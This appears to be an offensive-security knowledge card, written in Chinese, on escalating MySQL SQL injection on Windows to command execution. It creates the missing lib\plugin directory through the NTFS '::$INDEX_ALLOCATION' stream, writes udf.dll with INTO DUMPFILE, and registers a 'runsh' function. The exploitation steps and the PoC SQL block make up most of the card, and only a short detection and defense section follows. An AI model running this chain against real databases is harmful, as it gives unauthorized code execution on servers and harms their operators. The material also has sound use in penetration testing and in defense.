---
id: web-generic-sqli-mysql-windows-ntfs-ads-plugin-dir-create
title: MySQL Windows UDF 前提补齐：缺失 lib/plugin 目录时用 NTFS ADS `::$INDEX_ALLOCATION` 建目录，再 DUMPFILE 写 udf.dll
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-windows-ntfs-ads-plugin-dir-create
aliases:
- INDEX_ALLOCATION 建目录
- MySQL plugin 目录不存在
- udf.dll 写入失败绕过
- NTFS ADS 创建目录
- MySQL Windows UDF 前置
tags:
- sqli
- mysql
- udf
- windows
- ntfs
- ads
- directory-creation
- file-write
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V737
  verified_at: '2026-11-14T06:45:25+08:00'
  notes: '已对照原文核对：5.1+ plugin_dir 前置、<5.1 的 system32 放置差异、NTFS ADS :: 建 lib/plugin 目录、DUMPFILE 写 udf.dll、CREATE FUNCTION/调用命令与原文一致；与通用 UDF 卡 dedup related，本卡仅补 Windows 缺目录前置，理由成立。原文为通用备忘、无版本区间，未设 affected_versions。未执行 PoC。'
---

## 一句话结论

Windows 上 MySQL 5.1+ 的插件目录 `lib\plugin` 默认常常不存在，而 SQL 的 `INTO OUTFILE/DUMPFILE` 只能写文件不能建目录，导致 UDF 落盘直接失败；此时可用 NTFS 备用数据流语法 `::$INDEX_ALLOCATION` 对不存在的目录路径执行 `SELECT ... INTO DUMPFILE`，让系统把 `lib` 与 `lib\plugin` 目录创建出来，再按常规 UDF 链写入 `udf.dll`、`CREATE FUNCTION` 并执行命令。

## 原理

- **UDF 落地依赖固定目录**：MySQL >= 5.1 要求 UDF 共享库位于安装目录下的 `lib\plugin`（路径由 `@@plugin_dir` 给出）；< 5.1 放 `c:\windows\system32`（Windows 2003）或 `c:\winnt\system32`（Windows 2000）。写错目录时 `CREATE FUNCTION ... SONAME` 加载失败。
- **为什么目录常缺失**：MySQL 5.1+ 的 Windows 发行版默认不创建 `lib` 与 `lib\plugin`，而 SQL 层面没有 `mkdir`，`INTO OUTFILE/DUMPFILE` 只能创建文件；直接写 `...\lib\plugin\udf.dll` 会因父目录不存在而失败。
- **ADS 为什么能建目录**：NTFS 的 `::$INDEX_ALLOCATION` 是目录索引流。对不存在的目录路径以该流名执行写操作时，Windows 会先创建对应目录再处理流写入。利用这一点，`SELECT 1 INTO DUMPFILE 'C:\...\lib::$INDEX_ALLOCATION'` 创建 `lib`，再对 `lib\plugin::$INDEX_ALLOCATION` 执行同样操作创建 `plugin`。
- **后续与通用 UDF 链相同**：把十六进制 DLL 写入 `@@plugin_dir\udf.dll`，`CREATE FUNCTION <name> RETURNS STRING SONAME 'udf.dll'` 注册，调用该函数即以 mysqld 进程权限执行命令。需要 `FILE` 写权限、`secure_file_priv` 允许该目录，以及创建函数的权限。

## 触发条件

- 已获得可执行任意 SQL 的权限（注入点/数据库账号），当前用户具备 `FILE` 权限。
- 目标是 Windows 上的 MySQL，`@@plugin_dir` 指向的 `lib\plugin` 不存在或不可直接写。
- `secure_file_priv` 为空或允许插件目录；MySQL 服务进程权限足够（Windows 服务通常满足）。

## 利用步骤

1. 查询 `SELECT @@plugin_dir, @@version, @@secure_file_priv;`，拼接出 `...\lib` 与 `...\lib\plugin` 路径。
2. 用 ADS 创建两级目录：
   - `SELECT 1 INTO DUMPFILE 'C:\\Program Files\\MySQL\\MySQL Server 5.1\\lib::$INDEX_ALLOCATION';`
   - `SELECT 1 INTO DUMPFILE 'C:\\Program Files\\MySQL\\MySQL Server 5.1\\lib\\plugin::$INDEX_ALLOCATION';`
3. 写入 UDF DLL：`SELECT 0x<完整dll_hex> INTO DUMPFILE '...\\lib\\plugin\\udf.dll';`（`0xffff` 只是占位示意，必须替换为真实 DLL 字节）。
4. 按通用 UDF 链注册并执行：`CREATE FUNCTION runsh RETURNS STRING SONAME 'udf.dll'; SELECT runsh('whoami');`，详见既有卡 [[pentest-privilege-escalation-mysql-udf-dumpfile-root]]。
5. 清理：`DROP FUNCTION runsh;`。

## PoC

```sql
-- 1. 路径确认
SELECT @@plugin_dir, @@version, @@secure_file_priv;

-- 2. NTFS ADS 创建缺失目录（按实际安装路径替换）
SELECT 1 INTO DUMPFILE 'C:\\Program Files\\MySQL\\MySQL Server 5.1\\lib::$INDEX_ALLOCATION';
SELECT 1 INTO DUMPFILE 'C:\\Program Files\\MySQL\\MySQL Server 5.1\\lib\\plugin::$INDEX_ALLOCATION';

-- 3. 写 UDF DLL（0x... 为真实 DLL 的完整十六进制）
SELECT 0x<dll_hex> INTO DUMPFILE 'C:\\Program Files\\MySQL\\MySQL Server 5.1\\lib\\plugin\\udf.dll';

-- 4. 注册与执行
CREATE FUNCTION runsh RETURNS STRING SONAME 'udf.dll';
SELECT runsh('whoami');
```

## 变体与关联

- **通用 UDF 链**：写库、注册 `sys_eval`/`runsh`、执行命令的完整流程见 [[pentest-privilege-escalation-mysql-udf-dumpfile-root]]，本卡只补 Windows 缺目录这一前置障碍。
- Linux 下 `@@plugin_dir` 一般已存在，无需 ADS；mysqld 非 root 时写插件目录会失败。
- 如果目标禁止写 `plugin_dir`，可改走日志写文件/`INTO OUTFILE` 写 WebShell，见 [[web-generic-sqli-mysql-outfile-general-log-webshell]]。
- 无 `CREATE FUNCTION` 权限时，UDF 这条路不通，应转向其他文件写入或数据外带。

## 检测与防御

- 监控 `@@plugin_dir` 下新增的 `.dll`、`CREATE FUNCTION ... SONAME`、`DROP FUNCTION`，以及请求 SQL 中出现 `::$INDEX_ALLOCATION` 的特征。
- 数据库账号撤销 `FILE`、`CREATE ROUTINE`、`INSERT` 到 `mysql.func` 等权限；`secure_file_priv` 指向受限目录。
- Windows 服务降权运行 MySQL，文件系统层限制其对插件目录的写入（AppLocker/WDAC、目录 ACL）。
- 出现可疑 UDF 时按事件响应排查进程与持久化。
